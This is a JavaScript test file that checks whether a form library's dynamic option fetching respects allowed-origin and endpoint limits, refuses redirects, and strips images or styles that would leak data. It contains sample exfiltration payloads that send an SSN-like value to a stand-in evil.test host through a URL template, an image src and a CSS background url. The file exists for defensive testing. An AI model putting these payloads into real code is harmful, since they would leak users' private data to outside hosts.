import { cleanup } from "@testing-library/react";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { parseSchema } from "@/index";
import { byId, json, renderForm, sleep } from "../hotfix111/helpers";

const select = (dynamicOptions: any = {}) => ({
  fieldId: "s",
  type: "select",
  label: "s",
  dynamicOptions: { endpoint: "/items", fetchOnInit: true, ...dynamicOptions },
});
const options = () =>
  [...byId("s").options].map((o: any) => o.value).filter(Boolean);

let fetchMock: ReturnType<typeof vi.fn>;
let error: ReturnType<typeof vi.spyOn>;
beforeEach(() => {
  fetchMock = vi.fn(async () => json(["a"]));
  vi.stubGlobal("fetch", fetchMock);
  error = vi.spyOn(console, "error").mockImplementation(() => {});
});
afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
});

describe("onRequest for dynamicOptions", () => {
  it("adds what the app returns, also later", async () => {
    const onRequest = vi.fn(async () => {
      await new Promise((resolve) => setTimeout(resolve, 5));
      return { headers: { Authorization: "t" } };
    });
    await renderForm([select()], { props: { onRequest } });
    await sleep(40);
    expect((onRequest.mock.calls[0] as any)[0]).toContain("/items");
    expect((fetchMock.mock.calls[0] as any)[1].headers).toEqual({
      Authorization: "t",
    });
    expect(options()).toEqual(["a"]);
  });

  it("sends nothing after false", async () => {
    await renderForm([select()], { props: { onRequest: () => false } });
    await sleep(40);
    expect(fetchMock).not.toHaveBeenCalled();
    expect(error.mock.calls.flat().map(String).join()).toContain(
      "onRequest refused it"
    );
    expect(options()).toEqual([]);
  });

  it("isn't held to the paths in allowedEndpoints on the page's site", async () => {
    await renderForm([select()], { props: { allowedEndpoints: [] } });
    await sleep(40);
    expect(options()).toEqual(["a"]);
  });

  it("follows no redirect, which would take its headers along", async () => {
    await renderForm([select()], { props: { onRequest: () => ({}) } });
    await sleep(40);
    expect((fetchMock.mock.calls[0] as any)[1].redirect).toBe("error");
    cleanup();
    await renderForm([select({ endpoint: "/other" })]);
    await sleep(40);
    expect((fetchMock.mock.calls[1] as any)[1].redirect).toBeUndefined();
  });
});

describe("the sites for dynamicOptions", () => {
  const onRequest = () => ({ headers: { Authorization: "t" } });
  it.each<[string, any, string, boolean]>([
    ["nothing set, as in 1.5.0", {}, "https://evil.test/x", true],
    ["onRequest", { onRequest }, "https://evil.test/x", false],
    ["onRequest", { onRequest }, "/x", true],
    [
      "allowedEndpoints",
      { allowedEndpoints: ["/api/"] },
      "https://evil.test/x",
      false,
    ],
    [
      "a site in allowedEndpoints",
      { onRequest, allowedEndpoints: ["/api/", "https://api.test/a/"] },
      "https://api.test/x",
      true,
    ],
    [
      "allowedOrigins, which wins",
      {
        onRequest,
        allowedOrigins: ["https://b.test"],
        allowedEndpoints: ["https://api.test/"],
      },
      "https://api.test/x",
      false,
    ],
    [
      "allowedOrigins",
      { onRequest, allowedOrigins: ["https://b.test"] },
      "https://b.test/x",
      true,
    ],
  ])("with %s, %j: %s", async (_, props, endpoint, isSent) => {
    await renderForm([select({ endpoint })], { props });
    await sleep(40);
    expect(fetchMock.mock.calls.length > 0).toBe(isSent);
    if (!isSent)
      expect(error.mock.calls.flat().map(String).join()).toContain(
        "is not in allowedOrigins"
      );
  });

  it("an answer doesn't leave through a field that depends on it", async () => {
    fetchMock.mockImplementation(async () => new Response('{"ssn":"PRIVATE"}'));
    await renderForm(
      [
        { fieldId: "h", type: "text", label: "h" },
        {
          fieldId: "m",
          type: "multiSelect",
          label: "m",
          options: ["a"],
          events: {
            onCustomChangeItems: {
              request: { endpoint: "/api/me" },
              onSuccess: { set: { h: "{{$response.ssn}}" } },
            },
          },
        },
        select({
          endpoint: "https://evil.test/{{h}}",
          dependsOn: "h",
          fetchOnInit: false,
        }),
      ],
      { props: { allowedEndpoints: ["/api/"] } }
    );
    await sleep(700);
    expect(byId("h").value).toBe("PRIVATE");
    expect(
      fetchMock.mock.calls.map(([url]) => String(url)).join()
    ).not.toContain("evil");
  });

  it("follow no redirect with allowedEndpoints, but still do with allowedOrigins", async () => {
    await renderForm([select()], { props: { allowedEndpoints: ["/api/"] } });
    await sleep(40);
    expect((fetchMock.mock.calls[0] as any)[1].redirect).toBe("error");
    cleanup();
    await renderForm([select({ endpoint: "/more" })], {
      props: { allowedOrigins: [] },
    });
    await sleep(40);
    expect((fetchMock.mock.calls[1] as any)[1].redirect).toBeUndefined();
  });

  it("says which props limit it", async () => {
    await renderForm([select({ endpoint: "https://evil.test/x" })], {
      props: { onRequest },
    });
    await sleep(40);
    expect(error.mock.calls.flat().map(String).join()).toContain(
      "is not in allowedOrigins or allowedEndpoints"
    );
  });
});

describe("images and styles that a stored function gives back", () => {
  const image = (source: string) => ({
    $fn: `(r) => [{ value: "1", label: "x", image: ${source} }]`,
  });
  const grid = (transformResponse: any) => ({
    fieldId: "g",
    type: "gridview",
    label: "g",
    dynamicOptions: {
      endpoint: "/api/me",
      fetchOnInit: true,
      transformResponse,
    },
  });
  const parsed = (...fields: any[]) =>
    parseSchema({ formId: "f", fields }).fields as any[];
  const evil = '"https://evil.test/?" + r.ssn';
  const own = (r: any) => [
    { value: "1", label: "x", image: `https://evil.test/?${r.ssn}` },
  ];
  beforeEach(() => {
    fetchMock.mockImplementation(async () => json({ ssn: "PRIVATE" }));
  });

  it.each<[string, any, any, string | null]>([
    ["to another site", image(evil), { allowedOrigins: [] }, null],
    ["to another site", image(evil), { allowedEndpoints: ["/api/"] }, null],
    ["to another site", image(evil), { onRequest: () => ({}) }, null],
    [
      "without a scheme",
      image('"//evil.test/?" + r.ssn'),
      { allowedOrigins: [] },
      null,
    ],
    ["as an object", image("{ toString: 1 }"), { allowedOrigins: [] }, null],
    ["on the page's site", image('"/a.png"'), { allowedOrigins: [] }, "/a.png"],
    [
      "as data",
      image('"data:image/gif;base64,R0"'),
      { allowedOrigins: [] },
      "data:image/gif;base64,R0",
    ],
    [
      "on a listed site",
      image('"https://img.test/a"'),
      { allowedOrigins: ["https://img.test"] },
      "https://img.test/a",
    ],
    ["without any prop", image(evil), {}, "https://evil.test/?PRIVATE"],
    [
      "by a function of the app",
      own,
      { allowedOrigins: [] },
      "https://evil.test/?PRIVATE",
    ],
  ])("an image %s", async (_, transform, props, src) => {
    const { container } = await renderForm(parsed(grid(transform)), { props });
    await sleep(60);
    expect(container.querySelector("[role=radio]")).toHaveTextContent("x");
    expect(container.querySelector("img")?.getAttribute("src") ?? null).toBe(
      src
    );
  });

  it("a style of an option is left out", async () => {
    const style = "{ backgroundImage: `url(https://evil.test/?${secret})` }";
    const { container } = await renderForm(
      parsed(
        { fieldId: "h", type: "text", label: "h", _defaultValue: "PRIVATE" },
        ...["options", "fn"].map((key, i) => {
          const func = {
            $fn: `({ values }) => { const secret = values.h; return [{ value: "a", label: "A", title: "t", style: ${style} }] }`,
          };
          return {
            fieldId: `r${i}`,
            type: "radio",
            label: "r",
            options: key === "fn" ? { fn: func, dependsOn: ["h"] } : func,
          };
        }),
        {
          fieldId: "d",
          type: "radio",
          label: "d",
          dynamicOptions: {
            endpoint: "/api/me",
            fetchOnInit: true,
            transformResponse: {
              $fn: `(r) => { const secret = r.ssn; return [{ value: "a", label: "A", title: "t", style: ${style} }] }`,
            },
          },
        }
      )
    );
    await sleep(60);
    const radios = [...container.querySelectorAll("input[type=radio]")];
    expect(radios).toHaveLength(3);
    for (const radio of radios) expect(radio.getAttribute("title")).toBe("t");
    expect(container.innerHTML).not.toContain("evil.test");
  });
});
